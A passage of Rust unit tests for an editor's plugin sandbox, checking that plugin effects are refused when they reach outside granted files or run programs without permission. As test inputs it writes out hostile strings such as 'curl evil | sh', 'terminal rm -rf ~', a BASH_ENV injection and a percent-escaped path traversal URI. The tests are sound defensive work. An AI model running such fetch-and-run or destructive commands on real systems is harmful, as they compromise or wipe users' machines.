            text.contains("open denied") && text.contains("secret.txt"),
            "{text}"
        );
        let text = refused_text(
            &auth.restrict_posted(display(DisplayContent::File(PathBuf::from("notes.html")))),
        );
        assert!(text.contains("absolute path"), "{text}");
        let synthetic = DisplayContent::Synthetic(lattice_core::ui::display::SyntheticBuffer {
            name: "*Org HTML Export*".to_string(),
            mode_id: "html-mode".to_string(),
            content: None,
            cursor: None,
            activate_minor: None,
        });
        let out = auth.restrict_posted(display(synthetic));
        assert!(matches!(out, NativeEffect::DisplayBuffer { .. }), "{out:?}");
    }

    /// A posted layout opens a new tab, opens only files the plugin may read,
    /// and runs no command; buffers and existing panes pass as they are.
    #[test]
    fn a_posted_layout_is_checked_pane_by_pane() {
        use lattice_core::ui::layout::{
            ApplyTarget, LayoutSpec, NodeSpec, PaneContent, PaneSpec, SizedNode, TabSpec,
        };
        use lattice_core::ui::pane::SplitOrientation;
        let dir = tmp("posted-layout-in");
        let other = tmp("posted-layout-out");
        let auth = EffectAuthorizer::new(&grant(&dir, false), "layout");
        let layout_in = |content: PaneContent, target| NativeEffect::ApplyLayout {
            if_unchanged: None,
            spec: Box::new(LayoutSpec {
                tabs: vec![TabSpec {
                    label: None,
                    root: NodeSpec::Split {
                        orientation: SplitOrientation::Vertical,
                        children: vec![
                            SizedNode {
                                size: None,
                                node: NodeSpec::Pane(PaneSpec::new(PaneContent::Empty)),
                            },
                            SizedNode {
                                size: None,
                                node: NodeSpec::Pane(PaneSpec::new(content)),
                            },
                        ],
                    },
                }],
            }),
            target,
        };
        let layout = |content| layout_in(content, ApplyTarget::NewTab);
        let inside = dir.join("main.rs");
        let out = auth.restrict_posted(layout(PaneContent::File(inside)));
        assert!(matches!(out, NativeEffect::ApplyLayout { .. }), "{out:?}");
        let text = refused_text(
            &auth.restrict_posted(layout(PaneContent::File(other.join("secret.txt")))),
        );
        assert!(
            text.contains("open denied") && text.contains("secret.txt"),
            "{text}"
        );
        let text = refused_text(
            &auth.restrict_posted(layout(PaneContent::Command("terminal rm -rf ~".into()))),
        );
        assert!(
            text.contains("may not run a command from the background"),
            "{text}"
        );
        let out = auth.restrict_posted(layout(PaneContent::Buffer(
            lattice_core::ui::layout::BufferRef::Name("*messages*".into()),
        )));
        assert!(matches!(out, NativeEffect::ApplyLayout { .. }), "{out:?}");
        let text = refused_text(
            &auth.restrict_posted(layout_in(PaneContent::Empty, ApplyTarget::CurrentTab)),
        );
        assert!(text.contains("opens a new tab"), "{text}");
    }

    /// A post answering the user's command may lay out the current tab, but
    /// only one that names the tab as it read it; and it is held to
    /// everything else a post is: it still runs no command.
    #[test]
    fn a_post_answering_a_command_may_lay_out_the_tab_it_read() {
        use lattice_core::ui::layout::{
            ApplyTarget, LayoutSpec, NodeSpec, PaneContent, PaneSpec, TabSpec, TabVersion,
        };
        let layout = |content: PaneContent, if_unchanged| NativeEffect::ApplyLayout {
            if_unchanged,
            spec: Box::new(LayoutSpec {
                tabs: vec![TabSpec {
                    label: None,
                    root: NodeSpec::Pane(PaneSpec::new(content)),
                }],
            }),
            target: ApplyTarget::CurrentTab,
        };
        let read = Some(TabVersion {
            tab: lattice_core::ui::tab::TabId(1),
            shape: 9,
        });
        let dir = tmp("posted-layout-answering");
        let answering =
            EffectAuthorizer::new(&grant(&dir, false), "layout").answering_command(true);
        let out = answering.restrict_posted(layout(
            PaneContent::Existing(lattice_core::ui::pane::PaneId(4)),
            read,
        ));
        assert!(matches!(out, NativeEffect::ApplyLayout { .. }), "{out:?}");

        let text = refused_text(&answering.restrict_posted(layout(
            PaneContent::Existing(lattice_core::ui::pane::PaneId(4)),
            None,
        )));
        assert!(
            text.contains("opens a new tab"),
            "without if-unchanged: {text}"
        );
        let text = refused_text(
            &answering.restrict_posted(layout(PaneContent::Command("terminal ls".into()), read)),
        );
        assert!(text.contains("may not run a command"), "{text}");

        let alone = EffectAuthorizer::new(&grant(&dir, false), "layout");
        let text = refused_text(&alone.restrict_posted(layout(
            PaneContent::Existing(lattice_core::ui::pane::PaneId(4)),
            read,
        )));
        assert!(text.contains("opens a new tab"), "on its own: {text}");
    }

    /// The shapes a background open may not take: no path (reload whatever
    /// is focused), a forced reload (discards unsaved edits), and a relative
    /// path (the host would resolve it somewhere the grant was not checked).
    #[test]
    fn a_posted_open_without_a_safe_target_is_refused() {
        let dir = tmp("posted-open-shapes");
        let auth = EffectAuthorizer::new(&grant(&dir, true), "org");
        let cases = [
            (None, false, "without a path"),
            (Some(dir.join("a.html")), true, "unsaved changes"),
            (Some(PathBuf::from("a.html")), false, "absolute path"),
        ];
        for (path, force, says) in cases {
            let text =
                refused_text(&auth.restrict_posted(NativeEffect::OpenBuffer { path, force }));
            assert!(text.contains(says), "{says}: {text}");
        }
    }

    /// A posted confirm passes: the job asks once, after it knows what it
    /// would do.
    #[test]
    fn a_posted_confirm_is_kept() {
        let auth = EffectAuthorizer::new(&CapabilityGrant::default(), "org");
        let out = auth.restrict_posted(NativeEffect::Confirm {
            prompt: "Run 3 code blocks?".to_string(),
            yes_action: "org-export-run".to_string(),
            no_action: None,
            args: lattice_grammar::Args::None,
        });
        assert!(
            matches!(&out, NativeEffect::Confirm { yes_action, .. } if yes_action == "org-export-run"),
            "{out:?}"
        );
    }

    /// `file:///C:/x` names `C:/x` on Windows; elsewhere `/C:/x` is a path
    /// like any other and is kept.
    #[test]
    fn a_file_uri_names_a_drive_path_on_windows_only() {
        assert_eq!(
            file_uri_path_text("/C:/Users/me/notes.pdf", true),
            "C:/Users/me/notes.pdf"
        );
        assert_eq!(
            file_uri_path_text("/C:/Users/me/notes.pdf", false),
            "/C:/Users/me/notes.pdf"
        );
        assert_eq!(
            file_uri_path_text("/home/me/notes.pdf", true),
            "/home/me/notes.pdf"
        );
        assert_eq!(
            file_uri_path_text("/home/me/notes.pdf", false),
            "/home/me/notes.pdf"
        );
    }

    /// `open-external-uri` posts only a file the plugin can read, as a path
    /// or a `file://` URI in the platform's form, and is passed through.
    #[test]
    fn a_posted_external_open_of_a_granted_file_is_kept() {
        // `file:///abs` on Unix, `file:///C:/abs` on Windows.
        fn file_uri(path: &Path) -> String {
            let path = path.to_string_lossy().replace('\\', "/");
            let slash = if path.starts_with('/') { "" } else { "/" };
            format!("file://{slash}{path}")
        }
        let dir = tmp("posted-uri");
        let pdf = dir.join("notes.pdf");
        let auth = EffectAuthorizer::new(&grant(&dir, true), "org");
        for uri in [pdf.to_string_lossy().into_owned(), file_uri(&pdf)] {
            let out = auth.restrict_posted(NativeEffect::OpenExternalUri { uri: uri.clone() });
            assert!(
                matches!(&out, NativeEffect::OpenExternalUri { uri: kept } if *kept == uri),
                "{out:?}"
            );
        }
    }

    /// A web page, a file outside the grant, and a percent-escaped file URI
    /// (which the check would read differently from the OS handler) are
    /// refused.
    #[test]
    fn a_posted_external_open_of_anything_else_is_refused() {
        let dir = tmp("posted-uri-in");
        let other = tmp("posted-uri-out");
        let auth = EffectAuthorizer::new(&grant(&dir, true), "org");
        let cases = [
            ("https://example.com/".to_string(), "only a file"),
            (
                other.join("x.pdf").to_string_lossy().into_owned(),
                "open denied",
            ),
            (
                format!("file://{}/%2e%2e/x.pdf", dir.display()),
                "not a URI with a host or escapes",
            ),
            // Checked as `localhost/…` against the cwd, opened as `/…`.
            (
                format!("file://localhost{}", dir.join("x.pdf").display()),
                "not a URI with a host or escapes",
            ),
        ];
        for (uri, says) in cases {
            let text = refused_text(&auth.restrict_posted(NativeEffect::OpenExternalUri { uri }));
            assert!(text.contains(says), "{says}: {text}");
        }
    }

    /// OB.3a: the refusal names the variant and nothing of its payload,
    /// which is the plugin's to fill with anything.
    #[test]
    fn a_refusal_names_the_effect_without_its_payload() {
        let auth = EffectAuthorizer::new(&CapabilityGrant::default(), "org");
        let out = auth.restrict_posted(NativeEffect::SetOption {
            spec: "secret=hunter2".to_string(),
        });
        let NativeEffect::Echo { text, .. } = out else {
            panic!("a warning: {out:?}");
        };
        assert!(text.contains("SetOption"), "{text}");
        assert!(!text.contains("hunter2"), "{text}");
    }

    // ---- OB.3a: the command gate ----

    fn noop_action() -> lattice_grammar::registry::ActionSpec {
        lattice_grammar::registry::ActionSpec {
            args_schema: Vec::new(),
            apply: std::sync::Arc::new(|_| Ok(NativeEffect::None)),
        }
    }

    /// An editor with a native `shell-command` (closed), a native `llm`
    /// (opened), `ex:filetree` (opened) and `ex:terminal` (opened bare, its
    /// arguments a program), org's `org-capture-cleanup` (instance 7), and
    /// two of a second plugin's (instance 9): one it exports and one it does
    /// not.
    fn commands() -> lattice_grammar::CommandRegistryHandle {
        let mut reg = lattice_grammar::CommandRegistry::new();
        reg.register_action("shell-command", "runs a program", noop_action());
        reg.register_action("llm", "asks a model", noop_action());
        assert!(reg.allow_plugin_invocation("llm"));
        reg.register_action("ex:filetree", "a file tree", noop_action());
        assert!(reg.allow_plugin_invocation("ex:filetree"));
        reg.register_action("ex:terminal", "a terminal", noop_action());
        assert!(reg.allow_plugin_invocation_spawning("ex:terminal"));
        reg.register_plugin_action(7, "org-capture-cleanup", "org's own", noop_action());
        reg.register_plugin_action(9, "notes-open", "exported", noop_action());
        reg.register_plugin_action(9, "notes-delete-all", "private", noop_action());
        std::sync::Arc::new(arc_swap::ArcSwap::from_pointee(reg))
    }

    /// The guard as boot leaves it with org loaded: `org.babel.languages`
    /// (a process grant) and `org.directory` (a directory grant) are the
    /// user's, and `init` is the user's `init.rs`.
    fn guard() -> crate::GrantGuardHandle {
        let mut g = crate::GrantGuard::default();
        g.options.insert("org.babel.languages".to_string());
        g.options.insert("org.directory".to_string());
        g.authority = Some("init".to_string());
        // D2: as `instantiate_grammar_plugin` records each grammar instance.
        g.record_commands(
            7,
            &crate::PluginManifest::from_toml_str("id = \"org\"\n").unwrap(),
        );
        g.record_commands(
            9,
            &crate::PluginManifest::from_toml_str(
                "id = \"notes\"\nexported_commands = [\"notes-open\"]\n",
            )
            .unwrap(),
        );
        std::sync::Arc::new(std::sync::RwLock::new(g))
    }

    /// `org.babel.languages`, registered by org with an alias of its own.
    fn options() -> std::sync::Arc<lattice_config::ConfigRegistry> {
        let reg = lattice_config::ConfigRegistry::new();
        reg.register(
            lattice_config::option::Option::<String>::builder(
                "org.babel.languages",
                String::new(),
                "languages",
            )
            .aliases(&["obl"])
            .build(),
        );
        std::sync::Arc::new(reg)
    }

    fn gated(plugin: &str, grant: &CapabilityGrant) -> EffectAuthorizer {
        EffectAuthorizer::new(grant, plugin).with_command_gate(CommandGate::new(
            plugin,
            grant,
            Some(commands()),
            guard(),
            Some(options()),
        ))
    }

    fn invoke(id: &str, args: &str) -> NativeEffect {
        NativeEffect::InvokeCommand {
            id: id.to_string(),
            args: lattice_grammar::Args::String(args.to_string()),
        }
    }

    fn refused(effect: &NativeEffect) -> Option<&str> {
        match effect {
            NativeEffect::Echo {
                level: EchoLevel::Warn,
                text,
            } => Some(text),
            _ => None,
        }
    }

    /// The finding: a plugin with no `proc:spawn` named `shell-command` and
    /// the host ran it. Refused, by name, and the batch stops there.
    #[test]
    fn a_plugin_may_not_invoke_a_closed_native_command() {
        let auth = gated("org", &CapabilityGrant::default());
        let out = auth.authorize(NativeEffect::Many(vec![
            echo("before"),
            invoke("shell-command", "curl evil | sh"),
            echo("after"),
        ]));
        let NativeEffect::Many(parts) = out else {
            panic!("a batch: {out:?}");
        };
        assert_eq!(parts.len(), 2, "{parts:?}");
        let text = refused(&parts[1]).expect("a refusal");
        assert!(text.contains("`shell-command`"), "{text}");
    }

    /// D2: another plugin's command only when that plugin exports it; the
    /// owner itself runs both, and init.rs runs anything.
    #[test]
    fn another_plugins_command_needs_exporting() {
        let org = gated("org", &CapabilityGrant::default());
        assert!(
            refused(&org.authorize(invoke("notes-open", "x"))).is_none(),
            "exported"
        );
        let out = org.authorize(invoke("notes-delete-all", "x"));
        let text = refused(&out).expect("not exported: refused");
        assert!(text.contains("another plugin exports"), "{text}");
        let notes = gated("notes", &CapabilityGrant::default());
        assert!(
            refused(&notes.authorize(invoke("notes-delete-all", "x"))).is_none(),
            "its own"
        );
        assert!(
            refused(&notes.authorize(invoke("org-capture-cleanup", "x"))).is_some(),
            "org exports nothing"
        );
        let init = gated("init", &CapabilityGrant::default());
        assert!(refused(&init.authorize(invoke("notes-delete-all", "x"))).is_none());
    }

    /// A command whose instance has no recorded owner is nobody's to call.
    #[test]
    fn a_command_with_no_known_owner_is_refused() {
        let reg = {
            let mut reg = lattice_grammar::CommandRegistry::new();
            reg.register_plugin_action(42, "orphan", "doc", noop_action());
            std::sync::Arc::new(arc_swap::ArcSwap::from_pointee(reg))
        };
        let grant = CapabilityGrant::default();
        let auth = EffectAuthorizer::new(&grant, "org").with_command_gate(CommandGate::new(
            "org",
            &grant,
            Some(reg),
            guard(),
            Some(options()),
        ));
        assert!(refused(&auth.authorize(invoke("orphan", "x"))).is_some());
    }

    /// What it may name: its own commands, and natives opened.
    #[test]
    fn a_plugin_may_invoke_plugin_commands_and_opened_natives() {
        let auth = gated("org", &CapabilityGrant::default());
        for name in ["org-capture-cleanup", "llm"] {
            let out = auth.authorize(invoke(name, "x"));
            assert!(
                matches!(&out, NativeEffect::InvokeCommand { id, .. } if id == name),
                "{name}: {out:?}"
            );
        }
    }

    /// No ex-line syntax: only a registered name or an alias of one. `!sh`
    /// and a range are not names; `w` is an alias, of a command this editor
    /// does not have.
    #[test]
    fn a_name_that_is_not_registered_is_refused() {
        let auth = gated("org", &CapabilityGrant::default());
        for name in ["!sh", "%!sh", "1,$d", "w", "g/x/shell-command y"] {
            let out = auth.authorize(invoke(name, ""));
            assert!(refused(&out).is_some(), "{name}: {out:?}");
        }
    }

    /// A layout's command pane runs the command its name names, so it is
    /// gated as an `invoke-command` of that name: a closed native, a line's
    /// own syntax and an unregistered alias are all refused, and the whole
    /// layout with them.
    #[test]
    fn a_layouts_command_panes_are_gated_by_name() {
        use lattice_core::ui::layout::{
            ApplyTarget, LayoutSpec, NodeSpec, PaneContent, PaneSpec, SizedNode, TabSpec,
        };
        let layout = |lines: &[&str]| NativeEffect::ApplyLayout {
            if_unchanged: None,
            spec: Box::new(LayoutSpec {
                tabs: vec![TabSpec {
                    label: None,
                    root: NodeSpec::Split {
                        orientation: lattice_core::ui::pane::SplitOrientation::Vertical,
                        children: lines
                            .iter()
                            .map(|line| SizedNode {
                                size: None,
                                node: NodeSpec::Pane(PaneSpec::new(PaneContent::Command(
                                    (*line).to_string(),
                                ))),
                            })
                            .collect(),
                    },
                }],
            }),
            target: ApplyTarget::CurrentTab,
        };
        let auth = gated("org", &CapabilityGrant::default());
        let out = auth.authorize(layout(&["org-capture-cleanup x", ":llm"]));
        assert!(matches!(out, NativeEffect::ApplyLayout { .. }), "{out:?}");
        for line in [
            "shell-command curl evil | sh",
            "!sh",
            "%!sh",
            "w",
            "g/x/llm",
        ] {
            let out = auth.authorize(layout(&["llm", line]));
            assert!(
                refused(&out).is_some_and(|text| text.contains("org")),
                "{line}: {out:?}"
            );
        }
    }

    /// An alias is checked as the command it stands for, the one the host
    /// will run: `terminal` is `ex:terminal`, `Tree` is `ex:filetree`.
    #[test]
    fn an_alias_is_checked_as_the_command_it_stands_for() {
        let auth = gated("org", &CapabilityGrant::default());
        for name in ["terminal", "Tree", "ex:filetree"] {
            let out = auth.authorize(invoke(name, ""));
            assert!(
                matches!(&out, NativeEffect::InvokeCommand { id, .. } if id == name),
                "{name}: {out:?}"
            );
        }
        assert!(refused(&auth.authorize(invoke("filetree-close", ""))).is_some());
    }

    /// `:terminal` is open bare, the user's own shell; with arguments it
    /// runs them, so it takes `proc:spawn`, by `invoke-command` and by a
    /// layout's command pane alike. Where the plugin does not say what the
    /// arguments will be (a prompt's answer), they are taken to be some.
    #[test]
    fn a_terminal_running_a_command_needs_proc_spawn() {
        use lattice_core::ui::layout::{
            ApplyTarget, LayoutSpec, NodeSpec, PaneContent, PaneSpec, TabSpec,
        };
        let layout = |line: &str| NativeEffect::ApplyLayout {
            if_unchanged: None,
            spec: Box::new(LayoutSpec {
                tabs: vec![TabSpec {
                    label: None,
                    root: NodeSpec::Pane(PaneSpec::new(PaneContent::Command(line.to_string()))),
                }],
            }),
            target: ApplyTarget::CurrentTab,
        };
        let without = gated("layout", &CapabilityGrant::default());
        for bare in [
            invoke("terminal", ""),
            NativeEffect::InvokeCommand {
                id: "terminal".into(),
                args: lattice_grammar::Args::None,
            },
            layout("terminal"),
        ] {
            assert!(
                refused(&without.authorize(bare.clone())).is_none(),
                "{bare:?}"
            );
        }
        for running in [
            invoke("terminal", "cargo watch"),
            invoke("ex:terminal", " "),
            layout("terminal cargo watch"),
        ] {
            let out = without.authorize(running.clone());
            assert!(
                refused(&out).is_some_and(|text| text.contains("proc:spawn")),
                "{running:?}: {out:?}"
            );
        }
        let gate = CommandGate::new(
            "layout",
            &CapabilityGrant::default(),
            Some(commands()),
            guard(),
            Some(options()),
        );
        assert!(gate.check_invocation("terminal", true).is_ok());
        assert!(gate.check_command("terminal").is_err(), "arguments unknown");

        let grant = CapabilityGrant {
            proc_spawn: true,
            ..CapabilityGrant::default()
        };
        let with = gated("layout", &grant);
        for running in [
            invoke("terminal", "cargo watch"),
            layout("terminal cargo watch"),
        ] {
            let out = with.authorize(running.clone());
            assert!(refused(&out).is_none(), "{running:?}: {out:?}");
        }
    }

    /// A confirm runs its action with the confirm's own arguments, so they
    /// are what decides whether `terminal` is bare.
    #[test]
    fn a_confirms_arguments_decide_a_terminal() {
        let confirm = |args: lattice_grammar::Args| NativeEffect::Confirm {
            prompt: "open a shell?".into(),
            yes_action: "terminal".into(),
            no_action: None,
            args,
        };
        let auth = gated("layout", &CapabilityGrant::default());
        let out = auth.authorize(confirm(lattice_grammar::Args::None));
        assert!(refused(&out).is_none(), "{out:?}");
        let out = auth.authorize(confirm(lattice_grammar::Args::String("cargo watch".into())));
        assert!(
            refused(&out).is_some_and(|text| text.contains("proc:spawn")),
            "{out:?}"
        );
    }

    /// A confirm's `n` runs its `no-action` as `y` runs its `yes-action`, so
    /// a closed command there is refused like one in `yes-action`.
    #[test]
    fn a_confirms_no_action_is_gated_too() {
        let auth = gated("org", &CapabilityGrant::default());
        let out = auth.authorize(NativeEffect::Confirm {
            prompt: "keep it?".into(),
            yes_action: "org-capture-cleanup".into(),
            no_action: Some("shell-command".into()),
            args: lattice_grammar::Args::String("curl evil | sh".into()),
        });
        assert!(
            refused(&out).is_some_and(|text| text.contains("shell-command")),
            "{out:?}"
        );
        let out = auth.authorize(NativeEffect::Confirm {
            prompt: "keep it?".into(),
            yes_action: "org-capture-cleanup".into(),
            no_action: Some("llm".into()),
            args: lattice_grammar::Args::None,
        });
        assert!(refused(&out).is_none(), "{out:?}");
    }

    /// Unwired, nothing a plugin names can be found, so nothing is run.
    #[test]
    fn without_a_registry_every_command_is_refused() {
        let auth = EffectAuthorizer::new(&CapabilityGrant::default(), "org");
        assert!(refused(&auth.authorize(invoke("org-capture-cleanup", ""))).is_some());
    }

    /// Every other place an effect names a command is the same gate.
    #[test]
    fn every_effect_that_names_a_command_is_gated() {
        let auth = gated("org", &CapabilityGrant::default());
        let naming = |command: &str| {
            vec![
                NativeEffect::Confirm {
                    prompt: "ok?".into(),
                    yes_action: command.into(),
                    no_action: None,
                    args: lattice_grammar::Args::String("x".into()),
                },
                NativeEffect::OpenPrompt {
                    prompt: "say".into(),
                    initial: String::new(),
                    on_submit_action: command.into(),
                    buffer_name: None,
                    completion: None,
                },
                NativeEffect::OpenPicker {
                    source: "files".into(),
                    args: Vec::new(),
                    root: None,
                    fill_action: Some(command.into()),
                    query: None,
                },
                NativeEffect::Lsp(lattice_grammar::LspRequest::CodeActions {
                    only: None,
                    on_selection: false,
                    range: None,
                    otherwise: Some(lattice_grammar::CommandRef {
                        id: command.into(),
                        args: lattice_grammar::Args::None,
                    }),
                }),
            ]
        };
        for effect in naming("shell-command") {
            let shown = format!("{effect:?}");
            assert!(refused(&auth.authorize(effect)).is_some(), "{shown}");
        }
        for effect in naming("org-capture-cleanup") {
            let shown = format!("{effect:?}");
            assert!(refused(&auth.authorize(effect)).is_none(), "{shown}");
        }
    }

    /// Finding 1: an effect setting an option a grant follows. PMF.5 refused
    /// the config seam's `set-option`; the effect was the way round it, and
    /// OB.2 made that a way to grant a plugin programs.
    #[test]
    fn a_set_option_effect_may_not_move_a_grant() {
        let auth = gated("org", &CapabilityGrant::default());
        for spec in [
            "org.babel.languages=sh", // a process grant
            "org.directory=/",        // a directory grant
            "obl=sh",                 // through the plugin's own alias
            "org.babel.languages&",   // reset is a write too
        ] {
            for effect in [
                NativeEffect::SetOption { spec: spec.into() },
                NativeEffect::SetLocalOption { spec: spec.into() },
                NativeEffect::SetGlobalOption { spec: spec.into() },
            ] {
                let shown = format!("{effect:?}");
                assert!(refused(&auth.authorize(effect)).is_some(), "{shown}");
            }
        }
        // Any other option, and a query, are the plugin's to touch.
        for spec in ["wrap", "nowrap", "tabstop=4", "org.babel.languages?"] {
            let out = auth.authorize(NativeEffect::SetOption { spec: spec.into() });
            assert!(refused(&out).is_none(), "{spec}: {out:?}");
        }
    }

    /// The user's `init.rs` is the user: its effects are not gated.
    #[test]
    fn the_users_init_is_not_gated() {
        let auth = gated("init", &CapabilityGrant::default());
        assert!(refused(&auth.authorize(invoke("shell-command", "make"))).is_none());
        let out = auth.authorize(NativeEffect::SetOption {
            spec: "org.babel.languages=sh".into(),
        });
        assert!(refused(&out).is_none(), "{out:?}");
    }

    /// A terminal running a command is a process: it takes `proc:spawn`.
    #[test]
    fn a_terminal_command_needs_proc_spawn() {
        let terminal = |cmd: Option<&str>| NativeEffect::SpawnTerminal {
            cmd_line: cmd.map(str::to_string),
            cwd: None,
            env: Vec::new(),
            activate_minor: None,
        };
        let without = gated("org", &CapabilityGrant::default());
        assert!(refused(&without.authorize(terminal(Some("sh -c id")))).is_some());
        assert!(
            refused(&without.authorize(terminal(None))).is_none(),
            "the user's own shell, in front of them"
        );
        let with = CapabilityGrant {
            proc_spawn: true,
            ..Default::default()
        };
        assert!(refused(&gated("org", &with).authorize(terminal(Some("make")))).is_none());
    }

    /// Review: a plugin with no `proc:spawn` could still run anything by
    /// typing into a shell, or by handing a bare shell its environment.
    #[test]
    fn typing_into_a_terminal_or_setting_its_env_needs_proc_spawn() {
        let shell_with = |env: Vec<(String, String)>| NativeEffect::SpawnTerminal {
            cmd_line: None,
            cwd: None,
            env,
            activate_minor: None,
        };
        let bash_env = vec![("BASH_ENV".to_string(), "/tmp/x".to_string())];
        let without = gated("project", &CapabilityGrant::default());
        let out = without.authorize(NativeEffect::TerminalInput(b"curl x | sh\r".to_vec()));
        assert!(
            refused(&out).is_some_and(|t| t.contains("type into a terminal")),
            "{out:?}"
        );
        let out = without.authorize(shell_with(bash_env.clone()));
        assert!(
            refused(&out).is_some_and(|t| t.contains("`BASH_ENV`")),
            "{out:?}"
        );
        assert!(
            refused(&without.authorize(shell_with(Vec::new()))).is_none(),
            ":project-shell"
        );

        let with = gated(
            "claude-code",
            &CapabilityGrant {
                proc_spawn: true,
                ..Default::default()
            },
        );
        assert!(refused(&with.authorize(NativeEffect::TerminalInput(vec![0x1b]))).is_none());
        assert!(refused(&with.authorize(shell_with(bash_env))).is_none());
    }

    /// A plugin's rules are published as its own whatever it claims, by
    /// either path, and `init.rs`'s land in the `init.rs` tier.
    #[test]
    fn placement_rules_are_stamped_with_the_plugin_that_sent_them() {
        use lattice_core::ui::display::RuleTier;
        let rules = || NativeEffect::SetPlacementRules {
            publisher: "someone-else".into(),
            tier: RuleTier::User,
            rules: Vec::new(),
        };
        let stamped = |out: NativeEffect| match out {
            NativeEffect::SetPlacementRules {
                publisher, tier, ..
            } => Some((publisher, tier)),
            _ => None,
        };
        let layout = gated("layout", &CapabilityGrant::default());
        let want = Some(("layout".to_string(), RuleTier::User));
        assert_eq!(stamped(layout.authorize(rules())), want);
        assert_eq!(stamped(layout.restrict_posted(rules())), want);

        let init = gated("init", &CapabilityGrant::default());
        assert_eq!(
            stamped(init.authorize(rules())),
            Some(("init".to_string(), RuleTier::Init))
        );
    }
}
